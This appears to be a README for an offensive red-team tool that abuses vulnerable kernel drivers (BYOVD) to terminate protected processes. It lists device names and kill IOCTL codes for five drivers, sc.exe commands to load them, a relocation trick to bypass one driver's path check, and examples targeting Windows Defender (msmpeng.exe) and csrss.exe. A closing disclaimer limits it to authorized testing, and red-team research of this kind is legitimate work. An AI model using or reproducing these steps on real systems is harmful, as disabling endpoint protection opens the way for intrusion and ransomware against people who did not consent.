# Terminator - Red Team Process Killer

A collection of kernel-mode process termination tools leveraging vulnerable drivers (BYOVD) to kill protected processes from user mode.

## Project Structure

```
Terminator/
├── src/                     # C++ sources (one file per driver variant)
│   ├── terminator.hpp       # Shared class interface
│   ├── terminator_STProcessMonitorDriver.cpp
│   ├── Terminator_libwasys.cpp
│   ├── terminator_MonProcessControl.cpp
│   ├── terminator_DCRCVDrv.cpp
│   └── terminator_Alinubx.cpp
├── driver/                  # Vulnerable drivers (included)
│   ├── ProcessMonitorDriver.sys   # STProcessMonitorDriver
│   ├── ilbwasys.sys
│   ├── MonProcessControl.sys
│   ├── DCRCVDrv.sys
│   └── Alinubx.sys
├── dist/                    # Compiled executables (build output)
├── build.ps1                # Build script for all variants
├── LICENSE
└── README.md
```

## Compilation

Requires MinGW-w64 (GCC) on Windows.

### Build everything

```powershell
powershell -ExecutionPolicy Bypass -File build.ps1
```

### Build a single variant

```powershell
powershell -ExecutionPolicy Bypass -File build.ps1 -Variant DCRCVDrv
```

### Manual build

```powershell
g++ --% src\<variant>.cpp -o dist\terminator_<Variant>.exe -Oz -ffunction-sections -fdata-sections -static -static-libgcc -static-libstdc++ -Wl,--gc-sections -W
```

Flags breakdown:

| Flag | Purpose |
|------|---------|
| `--%` | PowerShell stop-parsing token (passes args literally to g++) |
| `-Oz` | Optimize for minimum size |
| `-ffunction-sections` / `-fdata-sections` | Place each function/data in separate section |
| `-static` / `-static-libgcc` / `-static-libstdc++` | Static linking (no runtime DLL dependencies) |
| `-Wl,--gc-sections` | Linker garbage-collects unused sections |
| `-W` | Enable warnings |

Output: standalone static executables in `dist/`.

## Technical Focus

All variants share a common architecture:
- Enumerate running processes via `CreateToolhelp32Snapshot()`
- Case-insensitively match target process names
- Continuously monitor for target processes (300 ms interval)
- Send kernel-mode termination IOCTLs to the vulnerable driver

### Variants

| Variant | Executable | Driver Device | IOCTL | Input | Notes |
|---------|------------|---------------|-------|-------|-------|
| STProcessMonitorDriver | `dist\terminator_STProcessMonitorDriver.exe` | `\\.\STProcessMonitorDriver` | `0xB822200C` | 8 bytes (ULONG64 PID) | CVE-2026-0828 related |
| libwasys | `dist\terminator_libwasys.exe` | `\\.\WasysControl` | `0x22E00C` | 4 bytes (DWORD PID) | Direct IOCTL |
| MonProcessControl | `dist\terminator_MonProcessControl.exe` | `\\.\MonProcessControl` | `0x0022400C` | 4 bytes (DWORD PID) | Requires relocation to `C:\HONOR\MagicAnimation\MagicSpaceTurbo.exe` due to path check |
| DCRCVDrv | `dist\terminator_DCRCVDrv.exe` | `\\.\DCRCVDRV_U` | `0x2205C0` | 4 bytes (DWORD PID) | Cruciferra BYOVD driver (MocoMsys), input length check is `>= 4` |
| Alinubx | `dist\terminator_Alinubx.exe` | `\\.\Alinubx` | `0x222024` | 8 bytes (DWORD PID + DWORD exit status) | Cruciferra BYOVD driver (CnCrypt), exit status `0` = normal termination path |

### Code Analysis

**`Terminator::GetProcessPids()`**
- Creates a snapshot via `CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS)`
- Iterates all processes with `Process32First`/`Process32Next`
- Case-insensitive match against target process names
- Returns vector of matching PIDs

**`Terminator::ProcessKill()`**
- Opens a handle to the vulnerable driver device
- Enters an infinite monitoring loop (300 ms interval)
- For each discovered PID, sends the variant's kill IOCTL
- Logs only on kill attempts

**`Relocate()` (MonProcessControl only)**
- Copies the executable to `C:\HONOR\MagicAnimation\MagicSpaceTurbo.exe`
- Relaunches from there to bypass the driver's path validation
- Cleans up after execution

## Usage Guide

### Prerequisites

Load the appropriate vulnerable driver (requires Administrator):

```cmd
:: STProcessMonitorDriver
sc.exe create STProcessMonitorDriver type=kernel binPath=C:\Path\To\Terminator\driver\ProcessMonitorDriver.sys
sc.exe start STProcessMonitorDriver

:: libwasys
sc.exe create WasysControl type=kernel binPath=C:\Path\To\Terminator\driver\ilbwasys.sys
sc.exe start WasysControl

:: MonProcessControl
sc.exe create MonProcessControl type=kernel binPath=C:\Path\To\Terminator\driver\MonProcessControl.sys
sc.exe start MonProcessControl

:: DCRCVDrv
sc.exe create dcrc type=kernel binPath=C:\Path\To\Terminator\driver\DCRCVDrv.sys
sc.exe start dcrc

:: Alinubx
sc.exe create alinbx type=kernel binPath=C:\Path\To\Terminator\driver\Alinubx.sys
sc.exe start alinbx
```

### Run Terminator

All variants use the same syntax:

```cmd
<terminator_exe> -proc <process_name1> [process_name2] ...
```

Examples:

```cmd
dist\terminator_STProcessMonitorDriver.exe -proc notepad.exe
dist\terminator_libwasys.exe -proc msmpeng.exe csrss.exe
dist\terminator_MonProcessControl.exe -proc antivirus.exe
dist\terminator_DCRCVDrv.exe -proc msmpeng.exe
dist\terminator_Alinubx.exe -proc msmpeng.exe csrss.exe
```

### Output

```
[+] Connected to driver. Monitoring for processes...
[*] Sending IOCTL 0xB822200C to terminate PID 4188...
[+] Success! IOCTL sent for PID 4188.
```

For MonProcessControl, relocation messages appear first if not already in the expected path.

## Disclaimer

> **This tool is for authorized security research and red team exercises only.**
>
> Unauthorized use against systems you do not own or have explicit permission to test is illegal. The author assumes no liability for misuse. Ensure you have written authorization before deploying in any environment.
>
> The vulnerable drivers are intentionally flawed for demonstration purposes and should **never** be deployed in production.
